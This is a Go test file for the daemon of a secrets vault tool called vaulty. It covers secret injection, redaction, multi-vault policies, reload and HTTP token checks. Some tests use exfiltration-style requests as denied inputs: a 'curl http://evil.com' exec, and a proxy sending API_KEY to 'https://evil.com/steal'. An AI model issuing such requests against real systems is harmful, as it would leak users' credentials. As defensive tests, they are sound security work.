package daemon

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/djtouchette/vaulty/internal/policy"
	"github.com/djtouchette/vaulty/internal/vault"
)

// echoEnvCmd is a command that prints a variable. Allowed commands run without a
// shell and Windows has no echo program, so the test binary stands in for one.
func echoEnvCmd(varName string) string { return testBinary() + " print-env " + varName }

func testBinary() string {
	exe, err := os.Executable()
	if err != nil {
		panic(err)
	}
	return exe
}

func TestMain(m *testing.M) {
	if len(os.Args) == 3 && os.Args[1] == "print-env" {
		fmt.Println(os.Getenv(os.Args[2]))
		return
	}
	os.Exit(m.Run())
}

func setupTestDaemon(t *testing.T) *Daemon {
	t.Helper()

	dir := t.TempDir()
	vaultPath := filepath.Join(dir, "test.age")
	pass := "testpass"

	vault.Create(vaultPath, pass)
	v, _ := vault.Open(vaultPath, pass)
	v.Set("API_KEY", "sk_test_secret123")
	v.Set("DB_URL", "postgres://user:pass@localhost/db")

	cfg := &policy.Config{
		Vault: policy.VaultConfig{
			Path:        vaultPath,
			IdleTimeout: "1h",
			Socket:      filepath.Join(dir, "vaulty.sock"),
			HTTPPort:    0,
		},
		Secrets: map[string]policy.SecretPolicy{
			"API_KEY": {
				AllowedDomains: []string{"api.example.com"},
				InjectAs:       "bearer",
			},
			"DB_URL": {
				AllowedCommands: []string{testBinary(), "psql"},
				InjectAs:        "env",
			},
		},
	}

	vaults := map[string]*vault.Vault{"": v}
	d, err := New(vaults, cfg)
	if err != nil {
		t.Fatalf("New daemon: %v", err)
	}
	d.pidPath = filepath.Join(dir, "vaulty.pid")
	t.Cleanup(func() { d.zero() })

	return d
}

func TestDaemonHandleList(t *testing.T) {
	d := setupTestDaemon(t)
	resp := d.handleList()

	if !resp.OK {
		t.Fatalf("expected OK, got error: %s", resp.Error)
	}
	if len(resp.SecretList) != 2 {
		t.Errorf("expected 2 secrets, got %d", len(resp.SecretList))
	}

	found := make(map[string]bool)
	for _, s := range resp.SecretList {
		found[s.Name] = true
	}
	if !found["API_KEY"] || !found["DB_URL"] {
		t.Errorf("missing expected secrets: %v", resp.SecretList)
	}
}

func TestDaemonHandleExec(t *testing.T) {
	d := setupTestDaemon(t)

	resp := d.handleExec(context.Background(), Request{
		Command: echoEnvCmd("DB_URL"),
		Secrets: []string{"DB_URL"},
	})

	if !resp.OK {
		t.Fatalf("expected OK, got error: %s", resp.Error)
	}

	if strings.Contains(resp.Stdout, "postgres://") {
		t.Error("stdout should not contain raw secret")
	}
	if !strings.Contains(resp.Stdout, "[VAULTY:DB_URL]") {
		t.Errorf("stdout should contain redacted placeholder, got %q", resp.Stdout)
	}
}

func TestDaemonHandleExecDenied(t *testing.T) {
	d := setupTestDaemon(t)

	resp := d.handleExec(context.Background(), Request{
		Command: "curl http://evil.com",
		Secrets: []string{"DB_URL"},
	})

	if resp.OK {
		t.Error("expected denial")
	}
	if !strings.Contains(resp.Error, "not in allowlist") {
		t.Errorf("error should mention allowlist, got %q", resp.Error)
	}
}

func TestDaemonHandleProxyDenied(t *testing.T) {
	d := setupTestDaemon(t)

	resp := d.handleProxy(Request{
		Method: "GET",
		URL:    "https://evil.com/steal",
		Secret: "API_KEY",
	})

	if resp.OK {
		t.Error("expected denial for wrong domain")
	}
	if !strings.Contains(resp.Error, "not in allowlist") {
		t.Errorf("error = %q", resp.Error)
	}
}

func TestDaemonHandleProxy(t *testing.T) {
	// Set up a test HTTP server
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		auth := r.Header.Get("Authorization")
		if auth != "Bearer sk_test_secret123" {
			t.Errorf("auth = %q", auth)
		}
		w.WriteHeader(200)
		w.Write([]byte(`{"status":"ok"}`))
	}))
	defer server.Close()

	d := setupTestDaemon(t)
	// Override policy to allow test server domain
	d.config.Secrets["API_KEY"] = policy.SecretPolicy{
		AllowedDomains: []string{"127.0.0.1"},
		InjectAs:       "bearer",
	}

	resp := d.handleProxy(Request{
		Method: "GET",
		URL:    server.URL + "/v1/test",
		Secret: "API_KEY",
	})

	if !resp.OK {
		t.Fatalf("expected OK, got error: %s", resp.Error)
	}
	if resp.Status != 200 {
		t.Errorf("status = %d, want 200", resp.Status)
	}
}

func TestDaemonHTTPEndpoint(t *testing.T) {
	d := setupTestDaemon(t)

	mux := http.NewServeMux()
	mux.HandleFunc("/v1/request", d.handleRequest)

	ts := httptest.NewServer(mux)
	defer ts.Close()

	// Test list via HTTP
	reqBody, _ := json.Marshal(Request{Action: "list"})
	resp, err := http.Post(ts.URL+"/v1/request", "application/json", strings.NewReader(string(reqBody)))
	if err != nil {
		t.Fatalf("POST: %v", err)
	}
	defer resp.Body.Close()

	var daemonResp Response
	json.NewDecoder(resp.Body).Decode(&daemonResp)

	if !daemonResp.OK {
		t.Errorf("expected OK, got error: %s", daemonResp.Error)
	}
	if len(daemonResp.SecretList) != 2 {
		t.Errorf("expected 2 secrets, got %d", len(daemonResp.SecretList))
	}
}

func setupMultiVaultDaemon(t *testing.T) *Daemon {
	t.Helper()

	dir := t.TempDir()
	pass := "testpass"

	// Create default vault
	defaultPath := filepath.Join(dir, "vault.age")
	vault.Create(defaultPath, pass)
	defaultVault, _ := vault.Open(defaultPath, pass)
	defaultVault.Set("DEFAULT_KEY", "default-secret")

	// Create staging vault
	stagingPath := filepath.Join(dir, "vaults", "staging.age")
	vault.Create(stagingPath, pass)
	stagingVault, _ := vault.Open(stagingPath, pass)
	stagingVault.Set("STAGING_KEY", "staging-secret")

	cfg := &policy.Config{
		Vault: policy.VaultConfig{
			Path:        defaultPath,
			IdleTimeout: "1h",
			Socket:      filepath.Join(dir, "vaulty.sock"),
			HTTPPort:    0,
		},
		Secrets: map[string]policy.SecretPolicy{
			"DEFAULT_KEY": {
				AllowedDomains: []string{"api.example.com"},
				InjectAs:       "bearer",
			},
			"STAGING_KEY": {
				AllowedDomains: []string{"staging.example.com"},
				InjectAs:       "bearer",
				Vault:          "staging",
			},
		},
	}

	vaults := map[string]*vault.Vault{
		"":        defaultVault,
		"staging": stagingVault,
	}

	d, err := New(vaults, cfg)
	if err != nil {
		t.Fatalf("New multi-vault daemon: %v", err)
	}
	d.pidPath = filepath.Join(dir, "vaulty.pid")
	t.Cleanup(func() { d.zero() })

	return d
}

func TestMultiVaultHandleList(t *testing.T) {
	d := setupMultiVaultDaemon(t)
	resp := d.handleList()

	if !resp.OK {
		t.Fatalf("expected OK, got error: %s", resp.Error)
	}
	if len(resp.SecretList) != 2 {
		t.Errorf("expected 2 secrets across vaults, got %d", len(resp.SecretList))
	}

	found := make(map[string]string) // name -> vault
	for _, s := range resp.SecretList {
		found[s.Name] = s.Vault
	}
	if _, ok := found["DEFAULT_KEY"]; !ok {
		t.Error("missing DEFAULT_KEY in list")
	}
	if found["DEFAULT_KEY"] != "" {
		t.Errorf("DEFAULT_KEY vault = %q, want empty (default)", found["DEFAULT_KEY"])
	}
	if found["STAGING_KEY"] != "staging" {
		t.Errorf("STAGING_KEY vault = %q, want staging", found["STAGING_KEY"])
	}
}

func TestMultiVaultHandleExec(t *testing.T) {
	d := setupMultiVaultDaemon(t)

	// Request a secret from the staging vault via policy vault field
	d.config.Secrets["STAGING_KEY"] = policy.SecretPolicy{
		AllowedCommands: []string{testBinary()},
		InjectAs:        "env",
		Vault:           "staging",
	}

	resp := d.handleExec(context.Background(), Request{
		Command: echoEnvCmd("STAGING_KEY"),
		Secrets: []string{"STAGING_KEY"},
	})

	if !resp.OK {
		t.Fatalf("expected OK, got error: %s", resp.Error)
	}
	if !strings.Contains(resp.Stdout, "[VAULTY:STAGING_KEY]") {
		t.Errorf("stdout should contain redacted placeholder, got %q", resp.Stdout)
	}
}

func TestMultiVaultHandleExecExplicitVault(t *testing.T) {
	d := setupMultiVaultDaemon(t)

	// Use explicit vault in request (overrides policy)
	d.config.Secrets["STAGING_KEY"] = policy.SecretPolicy{
		AllowedCommands: []string{testBinary()},
		InjectAs:        "env",
	}

	resp := d.handleExec(context.Background(), Request{
		Command: echoEnvCmd("STAGING_KEY"),
		Secrets: []string{"STAGING_KEY"},
		Vault:   "staging",
	})

	if !resp.OK {
		t.Fatalf("expected OK, got error: %s", resp.Error)
	}
}

func TestMultiVaultNotLoaded(t *testing.T) {
	d := setupMultiVaultDaemon(t)

	d.config.Secrets["MISSING_KEY"] = policy.SecretPolicy{
		AllowedCommands: []string{testBinary()},
		InjectAs:        "env",
	}

	// Request a vault that doesn't exist
	resp := d.handleExec(context.Background(), Request{
		Command: echoEnvCmd("MISSING_KEY"),
		Secrets: []string{"MISSING_KEY"},
		Vault:   "production",
	})

	if resp.OK {
		t.Error("expected error for missing vault")
	}
	if !strings.Contains(resp.Error, "not loaded") {
		t.Errorf("error should mention vault not loaded, got %q", resp.Error)
	}
}

func TestDaemonRunAndStop(t *testing.T) {
	d := setupTestDaemon(t)

	ctx, cancel := context.WithTimeout(context.Background(), 500*time.Millisecond)
	defer cancel()

	err := d.Run(ctx)
	if err != nil {
		t.Fatalf("Run: %v", err)
	}
}

func post(t *testing.T, h http.Handler, token string, headers map[string]string, req Request) (int, Response) {
	t.Helper()
	body, _ := json.Marshal(req)
	r := httptest.NewRequest("POST", "http://127.0.0.1:19876/v1/request", strings.NewReader(string(body)))
	if token != "" {
		r.Header.Set("Authorization", "Bearer "+token)
	}
	for k, v := range headers {
		if k == "Host" {
			r.Host = v
		} else {
			r.Header.Set(k, v)
		}
	}
	w := httptest.NewRecorder()
	h.ServeHTTP(w, r)
	var resp Response
	json.Unmarshal(w.Body.Bytes(), &resp)
	return w.Code, resp
}

// Any web page can post to a localhost port, so the port must not trust it.
func TestHTTPListenerNeedsToken(t *testing.T) {
	d := setupTestDaemon(t)
	h := requireToken("right", http.HandlerFunc(d.handleRequest))
	for _, tt := range []struct {
		name, token string
		headers     map[string]string
		want        int
	}{
		{"no token", "", nil, 401},
		{"wrong token", "wrong", nil, 401},
		{"web page", "right", map[string]string{"Origin": "https://evil.example"}, 403},
		{"rebound host", "right", map[string]string{"Host": "evil.example:19876"}, 403},
		{"token", "right", nil, 200},
	} {
		if code, _ := post(t, h, tt.token, tt.headers, Request{Action: "list"}); code != tt.want {
			t.Errorf("%s: status %d, want %d", tt.name, code, tt.want)
		}
	}
}

func TestDomainOnlySecretCannotBeUsedByCommand(t *testing.T) {
	d := setupTestDaemon(t)
	resp := d.handleExec(context.Background(), Request{Command: echoEnvCmd("API_KEY"), Secrets: []string{"API_KEY"}})
	if resp.OK || !strings.Contains(resp.Error, "limited to HTTP requests") {
		t.Errorf("got %+v", resp)
	}
}

func TestAlsoInject(t *testing.T) {
	d := setupTestDaemon(t)
	sp := d.config.Secrets["DB_URL"]
	sp.AlsoInject = []string{"DB_NAME"}
	d.config.Secrets["DB_URL"] = sp
	d.vaults[""].Set("DB_NAME", "orders-production")
	req := Request{Command: echoEnvCmd("DB_NAME"), Secrets: []string{"DB_URL"}}

	d.redactor = newRedactor(d.vaults)
	if resp := d.handleExec(context.Background(), req); !resp.OK || !strings.Contains(resp.Stdout, "[VAULTY:DB_NAME]") {
		t.Errorf("DB_NAME was not injected: %+v", resp)
	}
	alone := Request{Command: echoEnvCmd("DB_NAME"), Secrets: []string{"DB_NAME"}}
	if resp := d.handleExec(context.Background(), alone); resp.OK || !strings.Contains(resp.Error, "no policy") {
		t.Errorf("on its own it needs a policy, got %+v", resp)
	}
	d.config.Secrets["DB_NAME"] = policy.SecretPolicy{AllowedCommands: []string{"psql"}}
	if resp := d.handleExec(context.Background(), req); resp.OK {
		t.Error("a policy of its own must still apply")
	}
}

func TestReload(t *testing.T) {
	d := setupTestDaemon(t)
	path := d.vaultPaths[""]
	d.configPath = filepath.Join(filepath.Dir(path), "vaulty.toml")
	toml := "[secrets.NEW_KEY]\nallowed_commands = ['" + testBinary() + "']\n"
	if err := os.WriteFile(d.configPath, []byte(toml), 0600); err != nil {
		t.Fatal(err)
	}
	v, _ := vault.Open(path, "testpass")
	v.Set("NEW_KEY", "new-secret-value")
	if err := v.Save(path, "testpass"); err != nil {
		t.Fatal(err)
	}
	use := Request{Command: echoEnvCmd("NEW_KEY"), Secrets: []string{"NEW_KEY"}}

	// The agent can edit the policy file, so asking is not enough.
	if resp := d.handleReload(Request{VaultPath: path, Passphrase: "guess"}); resp.OK {
		t.Fatal("reload accepted a wrong passphrase")
	}
	if resp := d.handleExec(context.Background(), use); resp.OK {
		t.Fatal("a refused reload still changed what is allowed")
	}
	if resp := d.handleReload(Request{VaultPath: path, Passphrase: "testpass"}); !resp.OK {
		t.Fatal(resp.Error)
	}
	resp := d.handleExec(context.Background(), use)
	if !resp.OK || !strings.Contains(resp.Stdout, "[VAULTY:NEW_KEY]") {
		t.Errorf("new secret unusable or not redacted: %+v", resp)
	}
}

// Opening one vault must not be a way to loosen the limits of another.
func TestReloadKeepsOtherVaultsPolicies(t *testing.T) {
	d := setupMultiVaultDaemon(t)
	d.vaultPaths["staging"] = filepath.Join(filepath.Dir(d.vaultPaths[""]), "vaults", "staging.age")
	d.configPath = filepath.Join(t.TempDir(), "vaulty.toml")
	if err := os.WriteFile(d.configPath, []byte("[secrets.DEFAULT_KEY]\n[secrets.STAGING_KEY]\n"), 0600); err != nil {
		t.Fatal(err)
	}
	if resp := d.handleReload(Request{VaultPath: d.vaultPaths["staging"], Passphrase: "testpass"}); !resp.OK {
		t.Fatal(resp.Error)
	}
	if got := d.config.GetSecretPolicy("DEFAULT_KEY").AllowedDomains; len(got) != 1 {
		t.Errorf("DEFAULT_KEY lost its limits: %v", got)
	}
}

func TestRedactsSameNameInTwoVaults(t *testing.T) {
	d := setupMultiVaultDaemon(t)
	d.vaults["staging"].Set("DEFAULT_KEY", "the-staging-one")
	got := newRedactor(d.vaults).RedactString("default-secret the-staging-one")
	if strings.Contains(got, "secret") || strings.Contains(got, "staging") {
		t.Errorf("got %q", got)
	}
}

func TestInvalidIdleTimeout(t *testing.T) {
	cfg := &policy.Config{Vault: policy.VaultConfig{IdleTimeout: "8 hours"}}
	if _, err := New(map[string]*vault.Vault{}, cfg); err == nil {
		t.Error("a mistyped idle_timeout should be reported, not ignored")
	}
}

func TestIsProcessAlive(t *testing.T) {
	if !IsProcessAlive(os.Getpid()) {
		t.Error("this process is alive")
	}
}
